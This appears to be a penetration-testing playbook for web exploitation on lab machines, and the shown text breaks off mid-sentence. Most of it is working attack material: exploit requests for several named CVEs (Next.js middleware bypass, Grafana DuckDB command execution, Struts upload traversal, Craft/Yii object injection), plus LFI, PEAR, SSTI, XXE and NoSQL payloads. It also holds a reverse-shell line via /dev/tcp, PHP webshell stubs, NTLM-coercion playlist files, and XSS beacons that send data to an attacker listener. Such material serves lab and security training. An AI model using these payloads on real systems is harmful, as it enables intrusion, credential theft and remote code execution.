# Web enumeration and exploitation

Web is the foothold on the majority of lab machines. Do the manual read *and*
the fuzzing — the intended path is often a comment, a stale link, or a login
form's error-message difference, none of which a fuzzer surfaces.

## Manual read first (2 minutes, high yield)

```bash
pwnloop x "curl -sik http://machine.htb/ | head -60"
pwnloop x "whatweb -a3 http://machine.htb"
pwnloop x "curl -s http://machine.htb/robots.txt; curl -s http://machine.htb/sitemap.xml"
```

Look for: framework and version in headers/meta, developer comments, email
addresses (username seeds), JS files referencing API paths, upload forms, any
parameter that looks like a filename or a URL.

## Before you fuzz: a SPA framework publishes its own route list and version

Single-page frameworks ship a build directory that is a better enumeration source
than any wordlist, because it is authoritative rather than a guess. Fetch it before
starting a scanner — it takes one request and it also pins the version you need for
the CVE hunt.

**Next.js** (`X-Powered-By: Next.js`, `/_next/` asset paths). The page HTML names a
`buildId`; both files below are then unauthenticated static assets:

```bash
curl -s http://t/_next/static/<buildId>/_buildManifest.js    # every page route, incl. dynamic [param]
curl -s http://t/_next/static/chunks/main-<hash>.js \
  | grep -oE '"[0-9]+\.[0-9]+\.[0-9]+"' | sort -u            # the framework version, in the string table
```

The version is not in any header — it is a literal in the runtime chunk. Pin it
there, then run the CVE/PoC hunt as usual.

Same idea elsewhere: **Nuxt** `/_nuxt/builds/meta/*.json`, **Angular**
`main.*.js` + `ngDevMode`/`VERSION` literals, **Vite/React** the module graph in
`/assets/index-*.js`, **webpack** a leftover `*.js.map` (`sourcesContent` is the
original source). A `.map` file is the whole client source, unminified — always
check for one next to any bundle you care about.

**Server-rendered products leak their own version the same way — in asset
paths, not headers.** A Java webapp built on a webjar/module layout emits its
build version inside every static URL it renders
(`/webjars/<artifact>/<version>/…`, `/<product>-platform-<module>-webjar/<version>/`),
and a distribution package name often appears in a page comment or meta tag
alongside it. So when `-sV` gives you a product name and a servlet container but
no application version, do not stop at the banner and do not start fuzzing —
render one page and grep it:

```bash
curl -s http://t:8080/<app>/ | grep -oiE '<product>[^"<]*[0-9]+\.[0-9]+\.[0-9]+' | sort -u
```

The distinction that matters is between the *container* version (Jetty, Tomcat —
what nmap reports) and the *application* version (what the CVEs are written
against). Nmap gives you the first and it is almost never the vulnerable half.
Getting from "product X" to "X 15.10.8" is the entire difference between a CVE
search that returns the intended path and one that returns nothing actionable.

Fuzz afterwards for what the manifest cannot know about: server-only API routes,
backup files, and anything outside the framework's own router.

## Server-side framework debug pages: request a 404 before you fuzz

A framework left with its development error handler enabled (Phoenix `debug_errors`,
Django `DEBUG`, Rails development, Laravel `APP_DEBUG`, Express `errorhandler`) answers
a request for a path that does not exist with its **complete router table** — every
verb, path and handler module, including routes no page links to (admin, OAuth, file
proxies, "demo"/"dev" controllers). That is the whole directory-fuzzing phase for free
and it is exact, so do it first:

```bash
curl -s https://target/this-does-not-exist-xyz > 404.html
sed 's/<[^>]*>/ /g' 404.html | grep -oE '(GET|POST|PUT|PATCH|DELETE) +/[^ ]+( +[A-Za-z0-9_.]+)?' | sort -u
```

A 404 body that is tens of kilobytes is the tell. Then look for a route that actually
crashes (a 500): the same handler renders the stack trace with source paths **and the
request context** — headers, params and the decoded session (tokens, role ids, feature
flags). Triage what the session contains before doing anything else; it is the map of
the authorization model. Report the handler as a finding in its own right even when the
leaked session is yours: it leaks every other user's the same way.

**Each stack frame also renders the crashing file's own source — a few lines
either side of the fault — so the page is a source-code reader, not just a path
list.** Force the error to move: supply a *different* malformed input and the
fault lands on the next statement, printing the next window. On Laravel/Ignition
this walked an inline `routes/web.php` login closure line by line (omit a field →
`Undefined array key`; send a junk value → `Undefined variable` further down).
What you are hunting in that source is a **dev-only branch that keys on the
environment or a debug flag** — `if (App::environment()=="preprod") { login as
user 1 }`, `if (config('app.debug')) …`. That branch is a credential-free bypass
*if you can make the app believe it is in that environment*, which is the next
class.

## The request should not get to choose the environment (Laravel CVE-2024-52301)

A dev shortcut gated on `App::environment()` is only exploitable if the
environment is attacker-controllable. Laravel < 11.31.0 (and the 6–10 back-branches)
with PHP `register_argc_argv=On` reads `argv` even under the HTTP SAPI, so a query
string `?--env=<name>` *sets* the runtime environment for that request. Combined
with a `preprod`/`local`/`dev` branch read off the debug page, `POST
/login?--env=preprod` returns an authenticated session with no credentials. Pin
the Laravel version from the Ignition page and check it against 11.31.0 before
anything harder; the same shape (environment or profile chosen by an unauthenticated
request parameter) recurs in other frameworks' "active profile" selectors.

## A dashboard/BI tool with an embedded query engine is a file-read + RCE surface

Grafana, Metabase, Superset, Redash and friends ship a SQL/expression engine that
runs server-side. Pin the exact version from an unauthenticated health/version
endpoint (`/api/health` for Grafana returns `version`), then check it against the
known query-engine CVEs — these tools gain a critical one every year or two, and
the embedded engine usually runs as the service user, which in a container is
often **root**.

**Example — Grafana CVE-2024-9264** (11.0.0–11.0.5 / 11.1.x / 11.2.x; needs an
authenticated session, any role that can reach *SQL Expressions*): `POST
/api/ds/query` with a server-side `__expr__` datasource of `"type":"sql"` runs
the expression in a bundled **DuckDB**. `SELECT content FROM read_text('/etc/passwd')`
is an immediate arbitrary file read; the `shellfs` extension turns
`read_csv('<cmd> >/tmp/o 2>&1 |')` into command execution. Two operational
details that waste time if unknown:

- The expression runner only accepts **row-returning** statements. A bare `LOAD`,
  `INSTALL`, `SET` or `PRAGMA` 500s, and a multi-statement batch 400s — so a
  hand-rolled `LOAD shellfs; SELECT …` fails. The working form **prefixes
  `SELECT 1;`** so the whole batch returns a result set.
- Confirm the file-read path (pure `SELECT`) before fighting the exec extension;
  if the community-extension install is egress-blocked, the file read alone still
  exfiltrates configs, DBs and `/proc` where readable.

The method transfers across these products: version from the health endpoint →
the query endpoint → file read first → the exec path (a UDF, a language runtime,
an extension) second.

Isolation between environments is measured at the trust layer, not by hostname. When a
demo/staging/sandbox host is in scope, diff `/.well-known/openid-configuration` and
`/oauth/jwks` across the environments: an identical `kid`/`n` or an `issuer` that names
another host means shared signing material — a token minted on the weak host is valid on
the strong one the moment the issuer is enabled there.

## Edge middleware is not an authorization boundary — look for the internal-subrequest header

Frameworks that run authorization in "middleware" at the edge need a way to mark
their own internal re-entrant calls so middleware does not run twice. When that
marker is a plain request header, an outside caller can set it and the framework
skips the middleware — every route the matcher protects opens at once.

Probe: pick a route that redirects to a login, then re-send it with the marker.
A `307 → /signin` turning into `200` is the whole test.

**Example — Next.js CVE-2025-29927** (fixed 15.2.3 / 14.2.25 / 13.5.9 / 12.3.5):

```bash
curl -s -o /dev/null -w '%{http_code}\n' \
  -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware' \
  http://t/protected
```

Two follow-ups that matter more than the bypass itself:

- **Read the `matcher`.** `config = { matcher: ["/docs(.*)", "/api(.*)"] }` means
  the bypass unlocks the *API* too, not just the pages you noticed. The API is
  usually where the exploitable handler lives.
- **The app's own source is now reachable.** Server bundles under
  `.next/server/pages/**` contain compiled handlers with their literals intact —
  which is what turns this into a credential disclosure once you also hold a read
  primitive.

Generalise the shape rather than the header: any framework where a *request-supplied*
value decides "this is an internal call, skip the checks". Mitigation to recommend is
always two-part — patch, and strip the header at the reverse proxy.

## Directory and file fuzzing

```bash
W=/usr/share/seclists/Discovery/Web-Content
pwnloop x "feroxbuster -u http://machine.htb -w $W/raft-medium-directories.txt \
       -x php,txt,html,bak,zip -t 50 -o /engagements/$NAME/scans/ferox-80.txt"
```

If the app is clearly PHP/ASPX/etc., set `-x` to that extension plus `bak`,
`old`, `txt`, `zip`. Filter noise by size or status once you see the pattern
(`-S <size>` / `-C 404,403`).

A fuzz run that returns nothing is a `CLEAR` row in `## Coverage`, citing the
wordlist and the hit count — not a silence you leave unrecorded.

## Vhost fuzzing

```bash
pwnloop x "ffuf -u http://$T/ -H 'Host: FUZZ.machine.htb' \
       -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
       -fs <size-of-default-response> -o /engagements/$NAME/scans/vhost.json"
```

The `-fs` filter is mandatory — without it every response matches. Take the
size from an obviously-wrong host header first.

**Filter on what a wrong host actually returns, not on what the right one
returns.** Send a deliberately-bogus `Host:` before you fuzz and read the whole
response line: many stacks answer an unknown vhost with a **redirect**, not a
sized body, so `-fs <size-of-correct-vhost>` filters nothing and every candidate
"matches". If the baseline is a 302, filter the *code* (`-fc 302`). One request
up front turns an unreadable wall of hits into the two or three real names.

## Parameter fuzzing

```bash
pwnloop x "ffuf -u 'http://machine.htb/page.php?FUZZ=test' \
       -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs <size>"
```

## Vulnerability classes, in the order they usually appear on labs

**Exposed / unfinished installer — point it at a database you control.** An app
that redirects everything to its setup wizard (`?r=installer`, `/install`,
`/setup`, `install.php`) hasn't been configured, and most installers ask for a DB
*host* they will happily accept as anything reachable — including your box. The
target having no local DB is not a wall: stand up MariaDB/Postgres on the
VPN-facing attacker host (bound to `0.0.0.0`, a remotely-usable account), give the
installer your host/user/pass, let it create+populate the schema on your server,
and set the admin account in the final step. You now own an *installed* app and
its admin panel — pivot to the app's admin-only RCE (plugin/theme/template upload,
see the deserialization and upload notes below). Watch two things: (1) drive the
wizard with a persistent cookie jar so the CSRF cookie matches the form token on
every POST; (2) once its config points at your *remote* DB, every page round-trips
queries across the VPN — fire requests serially, or concurrency exhausts the
target's workers and wedges it.

**A CMS login/form that silently re-renders — no error, no session — is a stale
cached form token, not a wrong password.** Drupal and its forks (Backdrop) cache
anonymous pages, so the login page is served from cache with a `form_build_id`
that no longer exists in the server's form cache; a POST using it is dropped and
the form re-renders with *no* "unrecognized username/password" message — which
reads exactly like bad credentials and sends you to re-spray. Two fixes, both
required: (1) **bust the page cache** on the GET that fetches the form
(`&cb=$RANDOM`, or any unique query) so you get a live `form_build_id`; (2) **use
the exact `form_id` the fresh HTML carries**, not the one you assume — Backdrop's
login form id is `user_login`, not `user_login_form`. Confirm success by the
`302` + `Set-Cookie: SESS...`, never by the absence of an error. The general rule:
when a form POST produces neither success nor a validation error, suspect a
token/cache mismatch and re-pull the form uncached before doubting the creds.
Once in as admin, the module/theme installer is the RCE (see the upload-pivot
note above): upload a minimal module archive (a `.info` descriptor + a one-line
PHP `system()` file, `tar.gz`) via the manual installer; the install batch runs
through `core/authorize.php` as an AJAX batch, so drive `authorize.php?...&op=do_nojs`
to completion, and note the extracted file is served even when the batch reports
an enable error.

**Local file inclusion** — any parameter taking a path or template name.
```
?page=../../../../etc/passwd
?page=php://filter/convert.base64-encode/resource=index.php     # source disclosure
?page=/var/log/apache2/access.log                                # log poisoning → RCE
```
Source disclosure via the `php://filter` wrapper is the highest-value LFI
outcome: read `config.php`, `db.php`, `.env` and you usually have credentials.

**An allow-listed "log viewer" that `include()`s (not reads) is log-poisoning RCE
even with a `realpath()`+prefix check.** A guard like `realpath($f)` must start
with `/var/log` + `is_readable` only restricts *which* file — if the handler then
`include($f)`, any readable log you can write to executes as PHP. `access.log`
(write via `User-Agent`/request line) is the usual sink; drive command input with
`?c=<base64>` on the include request and keep the stub key quoted:
`<?php system(base64_decode($_GET['c']));?>`. **Caveat — the channel is one
mistake from permanently burned:** PHP compiles the whole log as one unit, so a
single syntax error anywhere in it (e.g. an unquoted `$_GET[c]` fatal on PHP 8, or
a stray byte from a quote mangled by your tooling) makes *every* later include
return 0 bytes until the log rotates. Build the payload in a real client (not
through a shell wrapper that eats quotes) and send simple, valid PHP; verify with a
cheap `<?php echo 7*7;?>` marker before anything complex.

**LFI → RCE via `pearcmd.php` when PEAR is installed.** If the include reaches an
absolute/traversed path *and* PHP has `register_argc_argv=On` with PEAR in
`include_path` (both visible in an exposed `phpinfo.php`), you don't need a log or
an upload — `pearcmd.php` turns the query string into `argv`. Include
`.../usr/share/php/PEAR/pearcmd.php` and use its `config-create` to write an
attacker string into an attacker path, then include that file:
```
?+config-create+/&<inc>=../../../../../usr/share/php/PEAR&<ns>=pearcmd&/<?=system($_GET[0])?>+/tmp/x.php
?<inc>=../../../../../tmp&<ns>=x&0=id            # include the planted stager
```
Check `register_argc_argv`, `include_path` and `allow_url_include` in `phpinfo`
first. **The `<?=`/`<?php` open tag must arrive as literal bytes** — `requests`/
`curl` percent-encode `<`/`>` and the planted file stays inert; send it with a
raw socket. This is the delivery for e.g. the Pterodactyl `/locales/locale.json`
unauth include (CVE-2025-49132), but the class is any PEAR-present PHP LFI.

**Path traversal in the URL *path* (not a parameter) needs `--path-as-is`.**
When the sink is a static/plugin/asset route — `/public/plugins/<id>/..%2f..` and
friends — `curl` and most HTTP libraries normalise `..` client-side and send the
collapsed path, so a live vulnerability returns a clean 404 and reads as patched.
`curl --path-as-is` (or a raw socket) sends the dots. Confirm with a file that
must exist (`/etc/passwd`) before trusting any negative result on this class.

Prioritise what you read: **the app's own state store first, not `/etc/passwd`.**
A file-read primitive against a packaged application is worth most when pointed
at its database and config — `grafana.db`, `*.sqlite`, `config.php`, `.env`,
`settings.py`, `application.yml`. Those hold the user table (crackable hashes),
the API keys, and the encryption key that decrypts everything else. Read the
config even when it looks empty: an entirely-commented stock config proves the
product's **documented default** signing/encryption key is in use, which turns
every stored secret in the database into cleartext.

Two structural limits worth recognising rather than retrying:

- The read is bounded by whatever namespace the app runs in. An Alpine/BusyBox
  `/etc/passwd` from an app you know is on Ubuntu means you are reading a
  **container**, and `/etc/shadow` there is the container's, not the host's.
  Note the container id from `/etc/hosts` — you will want it after a shell.
- **A handler that serves files by their declared size returns empty for
  `/proc`.** procfs reports `st_size` 0, so `/proc/self/environ`,
  `/proc/1/environ` and `/proc/self/cmdline` all come back zero-length even
  though the read succeeded. That is the mechanism, not a permission problem —
  the usual "read the process environment for deployment secrets" move is simply
  unavailable through this class of primitive.

**User-supplied XSLT / XML transform** — any "convert/prettify/render XML"
feature that accepts a stylesheet is handing you a Turing-complete language with
file I/O. Fingerprint the engine first: `system-property('xsl:vendor')` (libxslt
= Python lxml; Xalan/Saxon = Java, which additionally exposes Java extension
functions → direct RCE). For libxslt, the app frequently locks the *XML* parser
against XXE (`resolve_entities=False, no_network=True, load_dtd=False`) yet builds
the *stylesheet* with a default parser and no `XSLTAccessControl`, leaving the
transform's own I/O open:
```xml
<xsl:value-of select="document('file:///etc/fonts/fonts.conf')/fontconfig/dir[1]"/>  <!-- READ (XML only) -->
<exsl:document href="file:///path/evil" method="text">...</exsl:document>            <!-- WRITE (any type) -->
```
Map the surface with three probes: read a known XML file (text files throw
"Cannot resolve URI" — libxslt has no `unparsed-text`, so `document()` reads XML
only), `document('http://you/')` for SSRF (a miss is usually the target's egress
filter, not lxml), and an `exsl:document` write read back with `document()`.
**Write is the strong primitive** — no type restriction. Two traps that read as
"blocked": `exsl:document` will not create parent directories (missing dir →
silent transform abort), and it mangles newlines under `method="text"`, so write
any payload script as a single line of `;`-separated statements. Pivot write→RCE
by dropping a file into any interpreter directory something else executes (a cron
over a web-writable `scripts/`, a `.pth` in a writable venv, an overwritten app
module under mod_wsgi reload); exfil results base64-wrapped inside an XML file and
pull them back through the same `document()` reader when egress is filtered.

**File upload** — check what the filter actually validates: extension, MIME,
magic bytes. Bypasses: `.phtml`, `.php5`, `.phar`, double extension,
`.htaccess` upload, null byte on old stacks, valid image header + PHP tail.
Then find where the file landed (fuzz `/uploads/`, `/images/`, the response).

**Separate two independent questions: what the filter validates (the bytes) and
where the handler writes (the path).** A content filter can be airtight while the
*destination* is attacker-controlled through a settable property the framework
binds from request params. If the code is `copyFile(upload, new File(dir,
fileNameProperty))` and `fileNameProperty` has a public setter, override it with
a traversal to escape the intended directory and drop an executable file in the
web root — the image/MIME/magic-byte guards still pass because the bytes are a
real (polyglot) image. The class is "framework binds a filename/path param you
can also set directly"; the worked example is Struts 2 **CVE-2024-53677 /
S2-067** (6.0.0–6.3.0.2): send the file part as `Upload` plus a second field
`top.UploadFileName=../../shell.jsp`, body = `GIF89a`-prefixed JSP webshell,
content-type `image/gif`. When source is available (a `/download.action` or any
endpoint that ships the build context), read the upload handler to confirm the
sink and the exact property name rather than guessing. Pin the framework version
first and check its CVEs — this whole class is invisible from the upload form
alone.

**An upload that a person/bot then *opens* is a client-side NTLM coercion, not
a code-exec bug — the file never has to run.** When the app says a human or an
automated "reviewer" will *view/open/convert* your upload (an HR review, a
thumbnailer, a "we'll get back to you"), and especially when it names a Windows
client — "compatible with Windows Media Player", "opens in Office", a PDF/preview
handler — the win is to make that client authenticate to you. Supply a file
whose format resolves an external reference over SMB and start a capture
(`responder -I tun0 -v`), then crack the NetNTLMv2 and reuse it (SSH/WinRM/RDP,
or relay). Formats that coerce on open, by handler:
- **Windows Media Player**: an `.asx`/`.wax`/`.wvx` playlist with
  `<asx version="3.0"><entry><ref href="file://\\<tun0>\s\x.wmv"/></entry></asx>`
  — WMP resolves the `<ref>` UNC and authenticates. (This paid on a box whose
  upload said "compatible with Windows Media Player".)
- **Explorer/preview/generic**: `.lnk`, `.url` (`URL=file://<ip>/x` or
  `IconFile=\\<ip>\x`), `.scf`, `.library-ms`, `.searchConnector-ms`; Office docs
  with a remote template/`INCLUDEPICTURE \\<ip>\x`.
The reviewer usually fires within ~1 min; if the callback's username is a
service or a human account, that account is the foothold. Egress note: this
needs the target to reach *you* on 445 — cheap to confirm, and it is the whole
point when outbound is otherwise filtered. Class: any "upload → someone opens it"
feature is a coercion surface; pick the payload format from the opening handler.

**Attacker-controlled `.htaccess`** — when you can write a served directory (an
upload sink, a user-home hoster, `mod_userdir`), the `.htaccess` itself is the
payload, and what it grants is set by `AllowOverride`. Probe the grant first:
`AddType`/`AddHandler`/`SetHandler`/`Header`/`ErrorDocument` accepted = FileInfo;
`Options`/`php_flag` returning 500 = Options *not* delegated. With FileInfo but
no mod_php, you still get:
```apache
# arbitrary file read as the web user via ap_expr — no scripting needed
ErrorDocument 404 "%{file:/etc/passwd}"                 # renders file into the 404 body, no size limit
Header always set X-L "expr=%{base64:%{file:/path}}"    # small files; base64 avoids the newline-500 and the ~8KB header cap
SetHandler server-status                                # re-expose a globally-403 mod_status from your own dir
```
`%{file:}` reads regular files the worker can open (empty on `/proc` size-0
files). This is a full source-disclosure primitive — use it exactly like the
`php://filter` LFI outcome: read `config.php`/`stats.php`/`.env` for credentials
first. With mod_php present, `.htaccess` `php_value auto_prepend_file` /
`AddHandler ... .php` on your upload is direct RCE instead. (Also note
CVE-2025-66200, a `mod_userdir`+`suexec` bypass via FileInfo, ≤ 2.4.65.)

**Argument injection when the app shells out over user filenames (`zip <out>
*`, `tar`, `chown`, `convert`).** Any feature that archives/processes "your
files" by globbing a directory you can upload into is an argument-injection sink:
a filename that begins with `-` is parsed as an *option*, not a file. Confirm by
uploading a file named `-h`/`--help` and watching the tool print usage into the
response. Then weaponise per tool — for `zip 3.0`, upload three files: `-T`,
`--unzip-command=<cmd>` (a.k.a. `-TT`), and one real file; `<cmd>` runs (as the
web user) to "test" the archive and its stdout is reflected. Filename limits are
routine to dodge: a multipart `filename=` **truncates at `;`**, and `/` is
disallowed — build `/` at runtime (`$(pwd|head -c1)`) or hex-decode the whole
command on the box (`--unzip-command=echo <hex>|xxd -r -p|sh #`, the `#` eats the
archive path the tool appends). The sink is often `/bin/sh` (dash), so a bash
`>&` reverse shell fails — pipe a hex-decoded `bash -i >& /dev/tcp/…` into `bash`,
or just drop a webshell into a web-served dir and drive it. Class discovered on a
packet-capture app's "download all as zip".

**SQL injection** — test `'`, `"`, `\`, then order-by/union. Once confirmed, go
straight to `sqlmap` for extraction rather than hand-rolling:
```bash
pwnloop x "sqlmap -u 'http://machine.htb/x.php?id=1' --batch --dbs"
pwnloop x "sqlmap -u '...' --batch -D db -T users --dump"
pwnloop x "sqlmap -u '...' --batch --os-shell"     # when FILE privilege exists
```
When the sink is **second-order / admin-gated and reflects nothing** (a value you
POST is concatenated into an `INSERT` whose result is never shown), `sqlmap`
usually can't drive it — hand-roll a boolean oracle on whatever observable the
app leaks, most often **HTTP 200 vs 500** (a valid statement succeeds; a broken
one throws an uncaught DB exception). The one trap that silently wastes an hour:
the false-branch must error at **runtime, not parse time**, or it fires on *both*
branches and the oracle is stuck-on. On SQLite the reliable runtime error is
`load_extension(1)` (a missing-table reference parses on both branches; integer
overflow quietly promotes to float and never errors):
`x'||(SELECT CASE WHEN (<cond>) THEN 7 ELSE load_extension(1) END)||'` → true=200,
false=500. Binary-search `unicode(substr(...,i,1))` to pull each row. The class:
pick an error primitive whose cost is paid only when the condition is false.

**SSTI** — `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`. A rendered `49` means
RCE is usually one payload away (Jinja2, Twig, Freemarker, Velocity).

**Command injection** — parameters feeding ping/nslookup/convert/zip. Test
`;id`, `|id`, `$(id)`, `` `id` ``, `%0aid`. Blind: time-based (`;sleep 5`) or
out-of-band to your `tun0` listener.

**Deserialization** — PHP `unserialize` on a cookie, Java `rO0` base64, .NET
`ViewState`, Python pickle. Identify the magic bytes, then build a gadget.

**Auth bypass** — SQLi in login, default credentials, JWT `alg: none` or weak
HMAC secret (crack with `john`), IDOR on user IDs, password reset token
predictability, registration of an admin-named account.

**Known-CMS** — WordPress → `wpscan --url ... -e ap,at,u`. Anything else, get
the exact version and `searchsploit` it — then **also GitHub-search the CVE**
(`searchsploit` misses recent ones). Lab CMS installs are usually a single CVE
away from RCE. Fingerprint from headers/error pages (`X-Powered-By`), the admin
CP path, and cookie names even when the front page is a static template.

**Framework object-injection → include/`require` RCE.** When an endpoint builds
an object from user-supplied structure (Yii `createObject`, Symfony/Laravel
service definitions, Java/JS reflection), the win is instantiating a class whose
constructor/init does a file `include`/`require` or a `system` call. Method: find
the deserialization sink, read the framework's object-config rules (e.g. a
`__class` key often overrides the declared `class`, and the named `class` must be
a legal type for the slot or it won't attach), then point the gadget's file
argument at attacker-controlled content. *Example — Craft/Yii CVE-2025-32432:*
`POST actions/assets/generate-transform` with `handle[as x]` =
`{class: craft\behaviors\FieldLayoutBehavior, __class: yii\rbac\PhpManager,
__construct(){itemFile}}` → `PhpManager::init()`→`require(itemFile)`; CSRF from
`/actions/users/session-info`. Three traps that generalise to **any** blind
`require`/include RCE:
- **Output is blind** — the framework buffers/discards the include's output (the
  verbose error page is a `$_SESSION`/context dump, not your code's output).
  Prove exec with **side-effects only**: a `sleep` timing oracle, an HTTP/DNS
  callback, or a file write — never by grepping the response.
- **Get PHP into a readable file via session poisoning.** `GET
  ?p=admin/dashboard&a=<?=...?>` stores the payload as the session `__returnUrl`
  in `/var/lib/php/sessions/sess_<sid>`; then point `itemFile` there. The web
  server's own logs are often `root:adm` and unreadable by `www-data`, so
  log-poisoning fails where session-poisoning works.
- **Inject the raw `<?php`/`<?=` tag over a raw socket, not requests/curl** —
  HTTP clients percent-encode `<`/`>`, and a stored `%3C?php` never executes.
  Keep the stored payload space-free (`<?=` needs no trailing space; pass the
  command through a `$_GET` param read at trigger time).

**The app's own persisted state file, in a directory you can write, is code.**
Distinct from LFI: nothing user-supplied reaches an `include()` path here — the
app just persists small state as a *source file* in its data directory and
`require`s it every request. Counters, rate limiters, caches, installer
leftovers and "compiled" config all take this shape:

```php
<?php $GLOBALS['traffic_limiter'] = array( '<hash>' => '1771230844', );
```

Method:
1. **Find the data directory and its mode.** These are the paths an installer
   chmods loosely so the daemon can write them (`0777`, or group-writable to a
   group your foothold user is in). A bind-mounted volume shared with a container
   is the common modern shape — the host side and the container side have
   different owners, and the loose mode is how they were reconciled.
2. **You only need write on the *directory*.** A root-owned `0640` state file is
   still replaceable: unlink it and create your own. Check the directory bit
   before concluding the file is protected.
3. **Pick the file that is read earliest.** A rate limiter is consulted *before*
   request-body validation, so it executes on requests the app rejects — much
   easier to trigger than one that only runs on a valid, well-formed operation.
4. **Expect it to be one-shot.** The app rewrites the file with fresh state after
   the request, wiping your payload. Rather than racing it for a shell, have the
   payload write its output next to itself (`__DIR__."/.out"`) and read the result
   through the shared mount — a re-plant per command is cheap and deterministic,
   and a bind mount is a better channel than a reverse shell when the target's
   busybox may lack `nc -e` or `mkfifo`.
5. **Then ask what the execution is actually worth.** Here it landed as
   `nobody:www-data` in an unprivileged container with no socket and no secrets —
   a real finding, and not a step. Check `/proc/1/mountinfo` and the process's
   uid immediately so you spend no more time than the primitive deserves.

**SSTI — confirm the engine before the payload.** `{{7*7}}`→49 is Jinja2/Twig;
`${7*7}`→49 is Freemarker/JSP-EL; `#{7*7}` is Ruby/Thymeleaf; `<%= 7*7 %>` is
ERB/EJS. Then:
```
Jinja2:     {{cycler.__init__.__globals__.os.popen('id').read()}}
Jinja2 alt: {{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}
Twig:       {{['id']|filter('system')}}    or  {{_self.env.registerUndefinedFilterCallback('system')}}
Freemarker: <#assign x="freemarker.template.utility.Execute"?new()>${x("id")}
Velocity:   #set($e=$rt.getRuntime().exec("id"))
ERB:        <%= `id` %>
```

**SSTI — test the payload where the value is reflected *unescaped*, not where it is
escaped.** A field can echo into several places (profile, list, popup, a JSON/AJAX fragment)
with different escaping. `{{7*7}}` shows up literally on an autoescaped page yet renders `49` in
the one sink built by hand (string concatenation into `render`/`from_string`, an admin/preview
view, an AJAX HTML fragment). So a value that is inert on the obvious page is not proof of
"no SSTI" — enumerate every reflection of the input and fire the probe in the one that isn't
escaped. Django is the trap here: its templates are sandboxed (no `{{7*7}}` arithmetic on
strings, no `__globals__`), so a crash on `{{7*'7'}}` *confirms* server-side evaluation even
though direct RCE is blocked; pivot to reading exposed context objects (`{{ request }}`, and any
queryset/model the view passes in — `{{ users.values }}` dumps rows, often including secrets)
rather than concluding the sink is dead.

**NoSQL injection** (Mongo etc.) — auth bypass with operator injection:
```
POST body: {"user":{"$ne":null},"pass":{"$ne":null}}
query str: user[$ne]=x&pass[$ne]=x           # when the body is form-encoded
regex exfil: {"user":"admin","pass":{"$regex":"^a"}}   # boolean-blind, char by char
```

**XXE** — any XML sink (SOAP, SAML, DOCX/SVG/XML upload, REST accepting
`application/xml`):
```xml
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>
<!-- blind / OOB: pull an external DTD from your listener that exfils via a param entity -->
<!DOCTYPE r [<!ENTITY % p SYSTEM "http://<tun0>/e.dtd"> %p;]>
```
PHP targets: `php://filter/convert.base64-encode/resource=index.php` as the
entity to read source. `jar:`/`netdoc:` on Java, `expect://` if the module is
present for RCE.

**Deserialization** — identify the format by its magic, then build a gadget:
| Stack | Signal | Tool |
|---|---|---|
| Java | `rO0AB` (base64) / `AC ED 00 05` | `ysoserial` (CommonsCollections, etc.) |
| PHP | `O:8:"…":` in a cookie/param | hand-craft, or `phpggc` |
| .NET | `ViewState`, `AAEAAAD` base64 | `ysoserial.net` (`TypeConfuseDelegate`) |
| Python | `pickle` bytes / `gASV` | craft `__reduce__` → `os.system` |
| Ruby | `Marshal` / `_json` | universal-gadget chains |
| Node | `_$$ND_FUNC$$_` / `node-serialize` | IIFE payload |

**Prototype pollution** (JS) — `?__proto__[isAdmin]=true`, or a JSON body with
`"__proto__":{"x":"y"}`. Escalates to RCE when a gadget downstream (template
engine option, `child_process` opts) reads the polluted property.

**HTTP request smuggling** — front/back disagree on body length. Probe CL.TE and
TE.CL with a timing differential; confirmed smuggling → prefix another user's
request, bypass front-end auth, or poison the socket. High-effort; only on boxes
with a visible proxy layer.

**Web cache poisoning / deception** — unkeyed header (`X-Forwarded-Host`,
`X-Forwarded-Scheme`) reflected into a cached response → serve your payload to
others; or trick the cache into storing an authenticated page under a static
path.

**CORS / CSRF** — `Access-Control-Allow-Origin` reflecting `Origin` with
`Allow-Credentials: true` → read authed responses cross-site. Missing/weak CSRF
token on a state-changing route → forge the request. Both matter when the box
has an admin-bot that visits URLs you supply.

**Client-side to server-side** — an XSS on a page an admin bot visits is a
credential/cookie theft or an authed-action primitive, not just an alert box.
Chain it to reach an admin-only route.

**The admin bot runs ON the host, so its browser is your `127.0.0.1`.** The
highest-value use of an admin-visited XSS is not cookie theft — it is reaching an
endpoint that authorises on *source IP*. A handler gated on
`REMOTE_ADDR == '127.0.0.1'` (an internal LFI/API/debug route) returns nothing to
you but fires for the admin's browser, because that browser is local. So: find
the endpoint that answers ~empty to a direct request (a 1-byte body regardless of
params is the tell), then have the XSS `fetch()` it and exfiltrate the response. A
localhost IP check is not an authorisation boundary once you can drive a local
browser. Aim the read at what the *web user* (www-data) can reach — `.htpasswd`,
app config, Apache/nginx vhost confs, `/etc/passwd` — not a user's `~/.ssh` or
`user.txt`, which that account cannot read.

**Check *every* output sink for the injected field, not just the obvious one.** An app
can escape a value in one view and interpolate it raw in another: message *content* escaped
in the user's own chat, but the sender *username* rendered through `innerHTML` unescaped in
the moderator's review view. If the field you control renders safely where you can see it,
find the privileged/other view that renders it — register the payload *as the username*, not
in the message body. Read the client template for each place the value lands.

Three practical traps around the delivery, all of which read as "the XSS didn't
fire" when they are something else:

- **The payload's own reflection context can break it.** When your injected value is later
  re-fetched through a URL (the moderator view calls `get_user_messages?username=<payload>`),
  spaces, `#`, `&`, `+` in the payload corrupt that request so it never renders — the XSS
  looks dead but was never delivered. Keep the payload **space-free**: `<img src=x
  onerror=eval(atob('<base64-of-JS>'))>` survives a query-param round-trip where
  `onerror='var x = …'` (spaces, quotes) does not. Confirm execution separately from
  exfil — fire an unconditional canary (`new Image().src='http://you/RUN'`) as the first
  statement; if the canary lands but the data beacon doesn't, the bug is in your JS, not the
  delivery or egress.
- **Test exfil egress *direction* on a common port first.** The target reaching
  *out* to your listener can be port-filtered: callbacks to an arbitrary high port
  (`:8000`) may get zero hits while the identical payload to `:80`/`:443` lands
  immediately. Put the beacon on a common port, and keep one unconditional beacon
  in the payload so a hit proves JS-exec+egress independently of whether the LFI
  returned anything.
- **A hosted-upload cleaner races the bot.** If the XSS lives in an uploaded file
